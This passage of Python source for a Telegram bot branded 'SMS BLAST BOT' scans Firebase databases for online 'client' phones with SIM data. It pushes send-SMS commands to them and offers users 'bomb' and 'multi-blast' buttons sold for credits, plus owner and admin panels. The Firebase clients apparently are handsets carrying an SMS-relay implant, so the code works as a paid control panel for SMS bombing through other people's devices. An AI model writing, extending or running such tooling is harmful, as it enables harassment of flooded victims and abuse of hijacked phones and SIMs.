            CACHED_DEVICES = devices

            for fb in fbs:
                fb_id = fb["id"]
                fb_label = fb.get("label", fb["url"][:30])
                fb_online = sum(1 for dv in devices if dv["fb_id"] == fb_id)
                FB_DEVICE_COUNTS[fb_id] = {
                    "label": fb_label,
                    "online": fb_online,
                    "last_update": int(time.time())
                }
            LAST_SCAN_TIME = time.time()

            health_entry = {
                "timestamp": int(time.time()),
                "devices_found": len(devices),
                "dbs_scanned": len(fbs),
                "duration_sec": round(scan_duration, 2),
                "status": "healthy" if devices else "no_devices"
            }
            DEVICE_HEALTH_LOG.append(health_entry)
            if len(DEVICE_HEALTH_LOG) > 100:
                DEVICE_HEALTH_LOG = DEVICE_HEALTH_LOG[-100:]

            if devices:
                SCAN_STATUS = f"{em(EMOJI_CHECK, '🟢')} {len(devices)} ᴅᴇᴠɪᴄᴇs ᴏɴʟɪɴᴇ | ʟᴀsᴛ: {fmt_time(int(time.time()))}"
                log.info(f"[BG-SCAN] {len(devices)} devices online | {len(fbs)} DBs | {scan_duration:.1f}s")

                current_fb_ids = {fb["id"] for fb in fbs}
                stale_fb_ids = [k for k in FB_DEVICE_COUNTS if k not in current_fb_ids]
                for stale in stale_fb_ids:
                    FB_DEVICE_COUNTS.pop(stale, None)

                if not first_scan_done:
                    try:
                        await bot.send_message(
                            MAIN_OWNER,
                            f"{em(EMOJI_ROCKET, '🚀')} <b>{sc('background scanner active!')}</b>\n\n"
                            f"{em(EMOJI_PHONE, '📱')} ᴅᴇᴠɪᴄᴇs ᴏɴʟɪɴᴇ: <b>{len(devices)}</b>\n"
                            f"{em(EMOJI_FIRE, '🔥')} ғɪʀᴇʙᴀsᴇ ᴅʙs: <b>{len(fbs)}</b>\n"
                            f"{em(EMOJI_GEAR, '🔄')} ᴀᴜᴛᴏ-sᴄᴀɴ: ᴇᴠᴇʀʏ <b>1 ᴍɪɴᴜᴛᴇ</b>\n"
                            f"{em(EMOJI_WARNING, '⏱')} sᴄᴀɴ ᴛɪᴍᴇ: <b>{scan_duration:.1f}s</b>\n\n"
                            f"<i>{sc('bot is now running in ultra mode with per-user sessions.')}</i>",
                            parse_mode="HTML"
                        )
                    except Exception as e:
                        log.warning(f"Owner notify failed: {e}")
                    first_scan_done = True
            else:
                SCAN_STATUS = f"{em(EMOJI_CROSS, '🔴')} ɴᴏ ᴅᴇᴠɪᴄᴇs ᴏɴʟɪɴᴇ | ʟᴀsᴛ: {fmt_time(int(time.time()))}"

        except Exception as e:
            SCAN_STATUS = f"{em(EMOJI_CROSS, '❌')} ᴇʀʀᴏʀ: {str(e)[:30]}"
            log.error(f"[BG-SCAN] Error: {e}")
        finally:
            async with SCAN_LOCK:
                SCANNING_IN_PROGRESS = False

        await asyncio.sleep(_BACKGROUND_SCAN_INTERVAL)

def get_cached_devices() -> list:
    return CACHED_DEVICES

async def fb_get(base_url: str, path: str) -> dict:
    url = base_url.rstrip("/") + path
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(url, timeout=aiohttp.ClientTimeout(total=8)) as r:
                if r.status == 200:
                    txt = (await r.text()).strip()
                    if txt == "null" or not txt:
                        return {}
                    return json.loads(txt)
    except Exception as e:
        log.warning(f"fb_get {url}: {e}")
    return {}

async def fb_put(base_url: str, path: str, payload: dict) -> bool:
    url = base_url.rstrip("/") + path
    for attempt in range(3):
        try:
            async with aiohttp.ClientSession() as s:
                async with s.put(url, json=payload, timeout=aiohttp.ClientTimeout(total=6)) as r:
                    if 200 <= r.status < 300:
                        return True
        except Exception as e:
            log.warning(f"fb_put attempt {attempt+1}: {e}")
        await asyncio.sleep(0.5 * (attempt + 1))
    return False

def device_is_online(device_data: dict) -> bool:
    return any([
        device_data.get("isOnline"),
        device_data.get("online"),
        device_data.get("connected"),
        device_data.get("status") in ("online", "active", True, 1)
    ])

async def get_all_online_devices(d: dict) -> list:
    fbs = d.get("firebases", [])
    if not fbs:
        return []
    results = []
    current_fb_ids = {fb["id"] for fb in fbs}
    global CACHED_DEVICES
    CACHED_DEVICES = [dev for dev in CACHED_DEVICES if dev.get("fb_id") in current_fb_ids]

    _dev_sem = asyncio.Semaphore(15)

    async def fetch_one(fb: dict):
        shallow_url = fb["url"].rstrip("/") + "/clients.json?shallow=true"
        try:
            async with aiohttp.ClientSession() as s:
                async with s.get(shallow_url, timeout=aiohttp.ClientTimeout(total=10)) as r:
                    if r.status != 200:
                        return
                    txt = (await r.text()).strip()
                    if txt == "null" or not txt:
                        return
                    device_ids = json.loads(txt)
                    if not isinstance(device_ids, dict):
                        return

                    async def fetch_dev(dev_id: str):
                        try:
                            url = fb["url"].rstrip("/") + f"/clients/{dev_id}.json"
                            async with _dev_sem:
                                async with s.get(url, timeout=aiohttp.ClientTimeout(total=8)) as r2:
                                    if r2.status == 200:
                                        txt2 = (await r2.text()).strip()
                                        if txt2 == "null" or not txt2:
                                            return None
                                        dev_data = json.loads(txt2)
                                        if isinstance(dev_data, dict) and device_is_online(dev_data):
                                            name = dev_data.get("deviceName") or dev_data.get("name") or dev_id[:16]
                                            sims = dev_data.get("sims", [])
                                            return {
                                                "fb_id": fb["id"],
                                                "fb_url": fb["url"],
                                                "fb_label": fb.get("label", fb["url"][:30]),
                                                "dev_id": dev_id,
                                                "dev_name": name,
                                                "sims": sims,
                                            }
                        except Exception as e:
                            log.warning(f"Device fetch {dev_id}: {e}")
                        return None

                    dev_ids = list(device_ids.keys())
                    for i in range(0, len(dev_ids), 20):
                        batch = dev_ids[i:i+20]
                        dev_tasks = [fetch_dev(dev_id) for dev_id in batch]
                        dev_results = await asyncio.gather(*dev_tasks)
                        for res in dev_results:
                            if res:
                                results.append(res)
        except Exception as e:
            log.warning(f"fb_shallow_get {fb['url']}: {e}")

    await asyncio.gather(*(fetch_one(fb) for fb in fbs))
    return results

async def send_sms_via_device(fb_url: str, dev_id: str, sim_slot: int, to: str, message: str) -> bool:
    return await fb_put(
        fb_url,
        f"/clients/{dev_id}/webhookEvent/sendSms.json",
        {
            "from": sim_slot,
            "to": to.strip(),
            "message": message.strip(),
            "isSended": False,
            "timestamp": int(time.time())
        }
    )

async def check_membership(bot: Bot, uid: int, channel_id: str) -> bool:
    try:
        chat_id = int(str(channel_id).strip())
        member = await bot.get_chat_member(chat_id, uid)
        return member.status in ("member", "administrator", "creator")
    except Exception as e:
        log.error(f"Force Join check failed for channel {channel_id}: {e}")
        return False

async def user_joined_all(bot: Bot, uid: int, d: dict) -> tuple[bool, list]:
    if is_owner(uid, d):
        return True, []

    fj = d.get("force_join", {})
    if not fj.get("enabled", False):
        return True, []

    channels = fj.get("channels", [])
    missing = []
    for ch in channels:
        if ch.get("required", True):
            if not await check_membership(bot, uid, ch["id"]):
                missing.append(ch)
    return len(missing) == 0, missing

def force_join_text(missing: list) -> str:
    body = (
        f"{em(EMOJI_CROSS,'⛔')} <b>{bf('JOIN REQUIRED')}</b>\n"
        f"{SEP_THIN}\n"
        f"ɴɪᴄʜᴇ ᴅɪʏᴇ ᴄʜᴀɴɴᴇʟs ᴊᴏɪɴ ᴋᴀʀᴇɪɴ:\n\n"
    )
    for ch in missing:
        body += f"• <a href='{ch['link']}'>{ch.get('title','Channel')}</a>\n"
    body += f"\n<i>{sc('join ke baad /start karein ya refresh dabayein.')}</i>"
    return Q(body)

def force_join_kb(missing: list) -> InlineKeyboardMarkup:
    rows = []
    for ch in missing:
        rows.append([btn_url(f"ᴊᴏɪɴ {ch.get('title', 'Channel')}", ch["link"], EMOJI_BELL, "🔔", style="success")])
    rows.append([btn("ʀᴇғʀᴇsʜ / ᴄʜᴇᴄᴋ", "fj:check", EMOJI_GEAR, "🔄", style="primary")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def fmt_time(ts: int) -> str:
    return datetime.fromtimestamp(ts).strftime("%d/%m/%Y %H:%M")

def fmt_duration(seconds: int) -> str:
    if seconds < 60:
        return f"{seconds}s"
    return f"{seconds // 60}m {seconds % 60}s"

def owner_panel_text(d: dict, tab: int = 1) -> str:
    fbs     = d.get("firebases", [])
    owners  = d.get("owners", [])
    admins  = d.get("admins", [])
    users   = d.get("users", {})
    stats   = d.get("stats", {})
    videos  = d.get("videos", [])
    mode    = (f"{em(EMOJI_CHECK,'🟢')} ғʀᴇᴇ" if d.get("free_mode")
               else f"{em(EMOJI_CROSS,'🔴')} ᴀᴘᴘʀᴏᴠᴀʟ")
    fj_on   = d.get("force_join", {}).get("enabled", False)
    fj_st   = f"{em(EMOJI_CHECK,'🟢')} ᴏɴ" if fj_on else f"{em(EMOJI_CROSS,'🔴')} ᴏғғ"
    active  = len([s for s in USER_SESSIONS.values() if s.task and not s.task.done()])
    scan    = get_scan_status()

    # per-firebase summary
    fb_lines = []
    for i, (fb_id, fb_data) in enumerate(list(FB_DEVICE_COUNTS.items())[:5]):
        age    = int(time.time() - fb_data.get("last_update", 0))
        status = (em(EMOJI_CHECK,"🟢") if age < 60 else
                  em(EMOJI_WARNING,"🟡") if age < 300 else em(EMOJI_CROSS,"🔴"))
        fb_lines.append(f"  {status} {fb_data['label'][:20]}: {fb_data['online']} ᴏɴʟɪɴᴇ")
    extra = len(FB_DEVICE_COUNTS) - 5
    if extra > 0:
        fb_lines.append(f"  {em(EMOJI_STAR,'➕')} +{extra} more...")
    fb_summary = "\n".join(fb_lines) if fb_lines else f"  {em(EMOJI_WARNING,'😴')} ɴᴏ ᴅᴀᴛᴀ"

    body = (
        f"{em(EMOJI_CROWN,'👑')} <b>{bf('OWNER PANEL')}</b> — {_VERSION}\n"
        f"<i>Owner: {SUPER_ADMIN_NAME}</i>\n"
        f"{SEP}\n"
        f"{em(EMOJI_FIRE,'🔥')} ғɪʀᴇʙᴀsᴇ ᴅʙs   : <b>{len(fbs)}</b>\n"
        f"{em(EMOJI_CROWN,'👑')} sᴜᴘᴇʀ ᴀᴅᴍɪɴs  : <b>{len(owners)}</b>/6\n"
        f"{em(EMOJI_SHIELD,'🛡')} ᴀᴅᴍɪɴs        : <b>{len(admins)}</b>\n"
        f"{em(EMOJI_USERS,'👥')} ᴛᴏᴛᴀʟ ᴜsᴇʀs   : <b>{len(users)}</b>\n"
        f"{em(EMOJI_CAMERA,'🖼')} ᴍᴇᴅɪᴀ sʟᴏᴛs  : <b>{len(videos)}</b>\n"
        f"{em(EMOJI_CHECK,'📤')} ᴛᴏᴛᴀʟ sᴇɴᴛ    : <b>{stats.get('total_sent',0)}</b>\n"
        f"{em(EMOJI_BOMB,'💣')} ʙᴏᴍʙ ʜɪᴛs      : <b>{stats.get('total_bomb_hits',0)}</b>\n"
        f"{em(EMOJI_ROCKET,'🚀')} ᴀᴄᴛɪᴠᴇ sᴇɴᴅs  : <b>{active}</b>\n"
        f"{em(EMOJI_GIFT,'🔓')} ᴀᴄᴄᴇss ᴍᴏᴅᴇ   : {mode}\n"
        f"{em(EMOJI_BELL,'📢')} ғᴏʀᴄᴇ ᴊᴏɪɴ    : {fj_st}\n"
        f"{em(EMOJI_GEAR,'🔄')} sᴄᴀɴɴᴇʀ        : {scan}\n"
        f"{em(EMOJI_PHONE,'📱')} ᴘᴇʀ ᴅʙ:\n{fb_summary}\n"
        f"{SEP}"
    )
    return Q(body)

# ── Owner Panel 5-Tab keyboard ──────────────────────────────────
_OWNER_TABS = {1:"🚀 ᴏᴘs", 2:"👥 ᴜsᴇʀs", 3:"⚙️ sʏs", 4:"💰 ᴍᴏɴᴇʏ", 5:"📊 ʟᴏɢs"}

def _owner_tab_row(active: int) -> list:
    row = []
    for t, label in _OWNER_TABS.items():
        style = "success" if t == active else "primary"
        row.append(btn(label, f"owner:tab:{t}", style=style, sc_text=False))
    return row

def admin_panel_text(d: dict) -> str:
    users   = d.get("users", {})
    stats   = d.get("stats", {})
    banned  = d.get("banned", [])
    videos  = d.get("videos", [])
    mode    = (f"{em(EMOJI_CHECK,'🟢')} ғʀᴇᴇ" if d.get("free_mode")
               else f"{em(EMOJI_CROSS,'🔴')} ᴀᴘᴘʀᴏᴠᴀʟ")
    active  = len([s for s in USER_SESSIONS.values() if s.task and not s.task.done()])
    scan    = get_scan_status()
    body = (
        f"{em(EMOJI_SHIELD,'🛡')} <b>{bf('ADMIN PANEL')}</b> — {_VERSION}\n"
        f"{SEP}\n"
        f"{em(EMOJI_USERS,'👥')} ᴛᴏᴛᴀʟ ᴜsᴇʀs   : <b>{len(users)}</b>\n"
        f"{em(EMOJI_CROSS,'🚫')} ʙᴀɴɴᴇᴅ         : <b>{len(banned)}</b>\n"
        f"{em(EMOJI_CAMERA,'🖼')} ᴍᴇᴅɪᴀ sʟᴏᴛs  : <b>{len(videos)}</b>\n"
        f"{em(EMOJI_CHECK,'📤')} ᴛᴏᴛᴀʟ sᴇɴᴛ    : <b>{stats.get('total_sent',0)}</b>\n"
        f"{em(EMOJI_ROCKET,'🚀')} ᴀᴄᴛɪᴠᴇ sᴇɴᴅs  : <b>{active}</b>\n"
        f"{em(EMOJI_GIFT,'🔓')} ᴀᴄᴄᴇss ᴍᴏᴅᴇ   : {mode}\n"
        f"{em(EMOJI_GEAR,'🔄')} sᴄᴀɴɴᴇʀ        : {scan}\n"
        f"{SEP}"
    )
    return Q(body)

def user_home_text(uid: int, d: dict) -> str:
    udata     = d["users"].get(str(uid), {})
    fbs       = d.get("firebases", [])
    credits   = udata.get("credits", 0)
    scan_info = get_scan_status()
    dev_tag   = "<a href='https://t.me/flirts_x'>ㅤ⏤͟͟͞͞𝗙ʟɪʀᴛ𝗫ᴏ</a>"
    cfg       = d.get("welcome_config", {})
    tpl       = cfg.get("caption_template",
                        "ᴡᴇʟᴄᴏᴍᴇ {name}!\nᴛᴜᴍʜᴀʀᴇ ᴘᴀss <b>{credits}</b> ᴄʀᴇᴅɪᴛs ʜᴀɪɴ 🚀")
    name      = udata.get("name", "User")
    welcome   = (tpl.replace("{name}", name)
                    .replace("{credits}", str(credits))
                    .replace("{uid}", str(uid)))
    body = (
        f"{dev_tag}:\n"
        f"{em(EMOJI_ROCKET,'📱')} <b>{bf(f'SMS BLAST BOT {_VERSION}')}</b>\n"
        f"Owner: {SUPER_ADMIN_NAME}\n"
        f"{SEP_THIN}\n"
        f"{em(EMOJI_STAR,'➡️')} ʀᴏʟᴇ      : {role_tag(uid, d)}\n"
        f"{em(EMOJI_COIN,'🔗')} ᴄʀᴇᴅɪᴛs   : <b>{credits}</b>\n"
        f"{em(EMOJI_CHECK,'🤝')} ᴜsᴇs      : <b>{udata.get('uses', 0)}</b>\n"
        f"{em(EMOJI_FIRE,'🌟')} ᴀᴘɪs      : <b>{len(fbs)}</b> ғɪʀᴇʙᴀsᴇ(s)\n"
        f"{em(EMOJI_GEAR,'🔄')} sᴄᴀɴɴᴇʀ   : {scan_info}\n"
        f"{SEP_THIN}\n"
        f"{welcome}"
    )
    return Q(body)

def owner_kb(d: dict, tab: int = 1) -> InlineKeyboardMarkup:
    mode_lbl = (f"🔴 {sc('disable free')}", "owner:free:off") if d.get("free_mode") else (f"🟢 {sc('enable free')}", "owner:free:on")
    tab_rows = {
        1: [
            [btn("📤 sᴇɴᴅ sᴍs",    "owner:send",          EMOJI_ROCKET,"📤","success"),
             btn("💣 ʙᴏᴍʙ",         "bomb:home",           EMOJI_BOMB,  "💣","danger")],
            [btn("📋 ᴍᴜʟᴛɪ-ʙʟᴀsᴛ", "multi:home",          EMOJI_ROCKET,"📋","success"),
             btn("📝 ᴛᴇᴍᴘʟᴀᴛᴇs",   "tpl:owner",           EMOJI_STAR,  "📝","primary")],
            [btn("📢 ʙʀᴏᴀᴅᴄᴀsᴛ",   "owner:broadcast",     EMOJI_BELL,  "📢","primary"),
             btn("📡 ᴅᴇᴠɪᴄᴇs",     "owner:devices",       EMOJI_PHONE, "📡","primary")],
            [btn("🔄 ʀᴇғʀᴇsʜ",     "owner:refresh",       EMOJI_GEAR,  "🔄","primary"),
             btn("🛑 sᴛᴏᴘ ᴀʟʟ",    "owner:stopall",       EMOJI_CROSS, "🛑","danger")],
        ],
        2: [
            [btn("👥 ᴀʟʟ ᴜsᴇʀs",   "owner:users:list",    EMOJI_USERS, "👥","primary"),
             btn("🔍 sᴇᴀʀᴄʜ",      "owner:user_search",   EMOJI_GEAR,  "🔍","primary")],
            [btn("✅ ᴀᴘᴘʀᴏᴠᴇ",     "owner:approve:menu",  EMOJI_CHECK, "✅","success"),
             btn("🚫 ʙᴀɴ",          "owner:ban",           EMOJI_CROSS, "🚫","danger")],
            [btn("🔓 ᴜɴʙᴀɴ",       "owner:unban:menu",    EMOJI_CHECK, "🔓","success"),
             btn("👑 sᴜᴘᴇʀ ᴀᴅᴍɪɴs","owner:owners:menu",   EMOJI_CROWN, "👑","danger")],
            [btn("🛡 ᴀᴅᴍɪɴs",       "owner:admins:menu",   EMOJI_SHIELD,"🛡","primary"),
             btn("💳 ᴄʀᴇᴅɪᴛs ᴀʟʟ", "owner:credits:all",   EMOJI_COIN,  "💳","primary")],
            [btn("➕ ᴀᴅᴅ ᴄʀᴇᴅɪᴛs", "owner:credits:add",   EMOJI_GIFT,  "➕","success")],
        ],
        3: [
            [btn("🔥 ғɪʀᴇʙᴀsᴇ",    "owner:fb:menu:0",     EMOJI_FIRE,  "🔥","primary"),
             btn("🖼 ᴍᴇᴅɪᴀ ᴍɢʀ",   "media:home",          EMOJI_CAMERA,"🖼","primary")],
            [btn("🔗 ғᴏʀᴄᴇ ᴊᴏɪɴ",  "owner:fj:menu",       EMOJI_BELL,  "🔗","primary"),
             btn("⚙️ sᴇᴛᴛɪɴɢs",    "owner:settings",      EMOJI_GEAR,  "⚙️","primary")],
            [btn("🔒 ᴘʀᴏᴛᴇᴄᴛ",      "owner:protect",       EMOJI_LOCK,  "🔒","primary"),
             btn("💾 ʙᴀᴄᴋᴜᴘ",       "owner:backup",        EMOJI_CRYSTAL,"💾","primary")],
            [btn("🛠 ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ", "owner:maintenance",   EMOJI_WARNING,"🛠","danger")],
            [InlineKeyboardButton(text=mode_lbl[0], callback_data=mode_lbl[1])],
        ],
        4: [
            [btn("💳 ᴘʀɪᴄɪɴɢ",      "owner:pricing:menu",  EMOJI_MONEY, "💳","primary"),
             btn("🎁 ʀᴇᴅᴇᴇᴍ",       "owner:redeem:menu",   EMOJI_GIFT,  "🎁","primary")],
            [btn("➖ ᴅᴇᴅᴜᴄᴛ",       "owner:credits:deduct",EMOJI_CROSS, "➖","danger"),
             btn("💸 ᴅᴇᴅᴜᴄᴛ ᴀʟʟ",  "owner:deduct_all_credits",EMOJI_CROSS,"💸","danger")],
            [btn("➕ ᴀᴅᴅ ᴀʟʟ",       "owner:add_all_credits",EMOJI_GIFT, "➕","success"),
             btn("📊 ᴛʀᴀɴsғᴇʀ",     "owner:transfer:log",  EMOJI_COIN,  "💸","primary")],
            [btn("🏆 ʟᴇᴀᴅᴇʀʙᴏᴀʀᴅ", "owner:leaderboard",   EMOJI_CROWN, "🏆","primary"),
             btn("♻️ ʀᴇsᴇᴛ ᴀʟʟ",   "owner:credits:reset_all", EMOJI_CROSS, "♻️", "danger")],
        ],
        5: [
            [btn("📊 ᴀᴘɪ sᴛᴀᴛs",   "owner:stats",         EMOJI_CHART, "📊","primary"),
             btn("📜 ᴀᴄᴛɪᴠɪᴛʏ",    "owner:activity",      EMOJI_LIGHTNING,"📜","primary")],
            [btn("📱 sᴍs ʜɪsᴛᴏʀʏ", "owner:sms_history",   EMOJI_PHONE, "📱","primary"),
             btn("💣 ʙᴏᴍʙ ʟᴏɢ",   "owner:bomb:log",      EMOJI_BOMB,  "💣","primary")],
            [btn("🔒 ᴘʀᴏᴛᴇᴄᴛᴇᴅ",   "owner:protected_list",EMOJI_LOCK,  "🔐","primary"),
             btn("📊 ᴛʀᴀᴄᴋ",       "owner:track",         EMOJI_CHART, "📊","primary")],
        ],
    }
    rows = list(tab_rows.get(tab, tab_rows[1])) + [_owner_tab_row(tab)]
    return InlineKeyboardMarkup(inline_keyboard=rows)

def admin_kb(d: dict = None) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [btn("📤 sᴇɴᴅ sᴍs",    "admin:send",         EMOJI_ROCKET,"📤","success"),
         btn("💣 ʙᴏᴍʙ",         "bomb:home",          EMOJI_BOMB,  "💣","danger")],
        [btn("👥 ᴜsᴇʀs",        "admin:users:list",   EMOJI_USERS, "👥","primary"),
         btn("📊 sᴛᴀᴛs",        "admin:stats",        EMOJI_CHART, "📊","primary")],
        [btn("🚫 ʙᴀɴ",          "admin:ban",          EMOJI_CROSS, "🚫","danger"),
         btn("✅ ᴜɴʙᴀɴ",        "admin:unban:menu",   EMOJI_CHECK, "✅","success")],
        [btn("✅ ᴀᴘᴘʀᴏᴠᴇ",     "owner:approve:menu", EMOJI_CHECK, "✅","success"),
         btn("💳 ᴀᴅᴅ ᴄʀᴇᴅɪᴛs", "owner:credits:add",  EMOJI_COIN,  "💳","primary")],
        [btn("🖼 ᴍᴇᴅɪᴀ",        "media:home",         EMOJI_CAMERA,"🖼","primary"),
         btn("📢 ʙʀᴏᴀᴅᴄᴀsᴛ",   "admin:broadcast",    EMOJI_BELL,  "📢","primary")],
        [btn("📡 ᴅᴇᴠɪᴄᴇs",     "owner:devices",      EMOJI_PHONE, "📡","primary"),
         btn("🔄 ʀᴇғʀᴇsʜ",     "admin:refresh",      EMOJI_GEAR,  "🔄","primary")],
    ])

def user_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [btn("📤 sᴇɴᴅ sᴍs",     "user:send",        EMOJI_ROCKET,    "📤","success"),
         btn("💣 ʙᴏᴍʙ",          "bomb:home",        EMOJI_BOMB,      "💣","danger")],
        [btn("📋 ᴍᴜʟᴛɪ-ʙʟᴀsᴛ",  "multi:home",       EMOJI_ROCKET,    "📋","success"),
         btn("📝 ᴛᴇᴍᴘʟᴀᴛᴇs",    "tpl:user",         EMOJI_STAR,      "📝","primary")],
        [btn("💰 ᴄʀᴇᴅɪᴛs",      "user:credits",     EMOJI_COIN,      "💰","primary"),
         btn("🎁 ʀᴇᴅᴇᴇᴍ",       "user:redeem",      EMOJI_GIFT,      "🎁","primary")],
        [btn("👥 ʀᴇғᴇʀ & ᴇᴀʀɴ", "user:refer",       EMOJI_USERS,     "👥","primary"),
         btn("💸 ᴛʀᴀɴsғᴇʀ",     "user:transfer",    EMOJI_MONEY,     "💸","primary")],
        [btn("📜 sᴍs ʜɪsᴛᴏʀʏ",  "user:sms_history:0", EMOJI_LIGHTNING, "📜","primary"),
         btn("💳 ʙᴜʏ ᴄʀᴇᴅɪᴛs",  "user:pricing",     EMOJI_MONEY,     "💳","success")],
        [btn("📇 ᴄᴏɴᴛᴀᴄᴛs",     "contacts:home",    EMOJI_PHONE,     "📇","primary"),
         btn("📊 sᴛᴀᴛs",         "user:stats",       EMOJI_CHART,     "📊","primary")],
        [btn("ℹ️ ɪɴғᴏ",          "user:info",        EMOJI_CRYSTAL,   "ℹ️","primary"),
         btn("📹 ᴍᴇᴅɪᴀ",         "user:videos",      EMOJI_CAMERA,    "📹","primary")],
    ])

def media_home_kb(d: dict, page: int = 0) -> InlineKeyboardMarkup:
    videos   = d.get("videos", [])
    cfg      = d.get("welcome_config", {})
    ws       = cfg.get("welcome_slot", 0)
    per_page = 5
    total_p  = max(1, (len(videos) + per_page - 1) // per_page)
    page     = max(0, min(page, total_p - 1))
    start    = page * per_page
    rows = [[
        btn("➕ ᴀᴅᴅ sʟᴏᴛ",        "media:add",          EMOJI_CHECK,  "➕","success"),
        btn("📝 ᴡᴇʟᴄᴏᴍᴇ ᴛᴇxᴛ",   "media:welcome_text", EMOJI_ROCKET, "📝","primary"),
    ]]
    for i, item in enumerate(videos[start:start + per_page], start=start):
        mtype   = item.get("type","video")  if isinstance(item,dict) else "video"
        spoiler = item.get("spoiler",False) if isinstance(item,dict) else False
        icon    = "🖼" if mtype == "photo" else "📹"
        star    = " ⭐" if i == ws else ""
        sp_tag  = " 🙈" if spoiler else ""
        label   = f"{icon} #{i+1}{star}{sp_tag}"
        rows.append([
            btn(label,         f"media:slot:{i}",        EMOJI_CAMERA,icon, "primary",sc_text=False),
            btn("⭐ sᴇᴛ",      f"media:set_welcome:{i}", EMOJI_STAR,  "⭐", "success"),
            btn("📝 ᴄᴀᴘ",     f"media:caption:{i}",     EMOJI_ROCKET,"📝", "primary"),
            btn("🗑",           f"media:del:{i}:{page}",  EMOJI_CROSS, "🗑", "danger"),
        ])
    nav = []
    if page > 0:         nav.append(btn("◀", f"media:page:{page-1}", EMOJI_GEAR,"◀","primary"))
    if page < total_p-1: nav.append(btn("▶", f"media:page:{page+1}", EMOJI_GEAR,"▶","primary"))
    if nav: rows.append(nav)
    rows.append([
        btn("🗑 ᴅᴇʟᴇᴛᴇ ᴀʟʟ","media:bulk_del",EMOJI_CROSS,"🗑","danger"),
        btn("🔙 ʙᴀᴄᴋ","owner:tab:3",EMOJI_GEAR,"🔙","primary"),
    ])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def media_home_text(d: dict) -> str:
    videos = d.get("videos", [])
    cfg    = d.get("welcome_config", {})
    tpl    = cfg.get("caption_template", "(not set)")
    ws     = cfg.get("welcome_slot", 0)
    total  = len(videos)
    welcome_slot = f"Slot #{ws + 1}" if total > 0 else "none"
    body = (
        f"{em(EMOJI_CAMERA,'🖼')} <b>{bf('MEDIA MANAGER')}</b>\n"
        f"{SEP}\n"
        f"{em(EMOJI_STAR,'📌')} ᴡᴇʟᴄᴏᴍᴇ sʟᴏᴛ    : <b>{welcome_slot}</b>\n"
        f"{em(EMOJI_ROCKET,'📝')} ᴡᴇʟᴄᴏᴍᴇ ᴛᴇᴍᴘʟᴇᴛ :\n"
        f"<code>{tpl[:120]}</code>\n"
        f"{SEP}\n"
        f"{em(EMOJI_VIDEO,'📂')} ᴛᴏᴛᴀʟ sʟᴏᴛs    : <b>{total}</b>\n"
        f"{SEP_THIN}\n"
        f"<i>ᴠᴀʀɪᴀʙʟᴇs: {{name}} {{credits}} {{uid}}</i>"
    )
    return Q(body)

def videos_menu_kb(d: dict) -> InlineKeyboardMarkup:
    return media_home_kb(d)

def fb_menu_kb(d: dict, page: int = 0) -> InlineKeyboardMarkup:
    fbs = d.get("firebases", [])
    per_page = 8
    total_pages = max(1, (len(fbs) + per_page - 1) // per_page)
    page = max(0, min(page, total_pages - 1))
    
    start_idx = page * per_page
    end_idx = start_idx + per_page
    current_fbs = fbs[start_idx:end_idx]

    rows = [
        [
            btn("ᴀᴅᴅ ғɪʀᴇʙᴀsᴇ", "owner:fb:add", EMOJI_CHECK, "➕"),
            btn("📁 ᴀᴅᴅ ᴠɪᴀ ᴛxᴛ", "owner:fb:add_file", EMOJI_CHECK, "📄")
        ]
    ]
    for fb in current_fbs:
        label = fb.get("label", fb["url"].replace("https://", ""))
        if len(label) > 16:
            label = label[:14] + ".."
        rows.append([
            btn(label, "noop", EMOJI_FIRE, "🔥"),
            btn("ʀᴇᴍᴏᴠᴇ", f"owner:fb:del:{fb['id']}:{page}", EMOJI_CROSS, "🗑")
        ])
    
    nav_row = []
    if page > 0:
        nav_row.append(btn("◀️ ᴘʀᴇᴠ", f"owner:fb:menu:{page-1}", EMOJI_GEAR, "◀️"))
    if page < total_pages - 1:
        nav_row.append(btn("ɴᴇxᴛ ▶️", f"owner:fb:menu:{page+1}", EMOJI_GEAR, "▶️"))
    if nav_row:
        rows.append(nav_row)

    rows.append([btn("ʙᴀᴄᴋ", "owner:home", EMOJI_GEAR, "🔙")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def owners_menu_kb(d: dict) -> InlineKeyboardMarkup:
    owners = d.get("owners", [])
    rows = []
    if len(owners) < 6:
        rows.append([btn("ᴀᴅᴅ sᴜᴘᴇʀ ᴀᴅᴍɪɴ", "owner:owners:add", EMOJI_CHECK, "➕")])
    for oid in owners:
        if oid == MAIN_OWNER:
            rows.append([btn(f"{oid} (ᴍᴀɪɴ)", "noop", EMOJI_CROWN, "👑")])
        else:
            rows.append([btn(f"{oid}", "noop", EMOJI_CROWN, "🔱"), btn("ʀᴇᴍᴏᴠᴇ", f"owner:owners:del:{oid}", EMOJI_CROSS, "🗑")])
    rows.append([btn("ʙᴀᴄᴋ", "owner:home", EMOJI_GEAR, "🔙")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def admins_menu_kb(d: dict) -> InlineKeyboardMarkup:
    admins = d.get("admins", [])
    rows = [[btn("ᴀᴅᴅ ᴀᴅᴍɪɴ", "owner:admins:add", EMOJI_CHECK, "➕")]]
    for aid in admins:
        rows.append([btn(f"{aid}", "noop", EMOJI_SHIELD, "🛡"), btn("ʀᴇᴍᴏᴠᴇ", f"owner:admins:del:{aid}", EMOJI_CROSS, "🗑")])
    rows.append([btn("ʙᴀᴄᴋ", "owner:home", EMOJI_GEAR, "🔙")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def unban_menu_kb(d: dict, prefix: str) -> InlineKeyboardMarkup:
    banned = d.get("banned", [])
    rows = []
    for bid in banned:
        rows.append([btn(f"{bid}", f"{prefix}:unban:do:{bid}", EMOJI_CHECK, "🔓")])
    rows.append([btn("ʙᴀᴄᴋ", f"{prefix}:home", EMOJI_GEAR, "🔙")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def users_list_kb(d: dict, prefix: str, page: int = 0) -> tuple[str, InlineKeyboardMarkup]:
    users = d.get("users", {})
    items = list(users.items())
    per = 10
    start = page * per
    chunk = items[start:start + per]
    approved = d.get("approved", [])
    banned = d.get("banned", [])

    lines = [f"{em(EMOJI_STAR, '👥')} <b>{sc('users')} ({len(items)} ᴛᴏᴛᴀʟ)</b>\n"]
    for uid_str, udata in chunk:
        uid = int(uid_str)
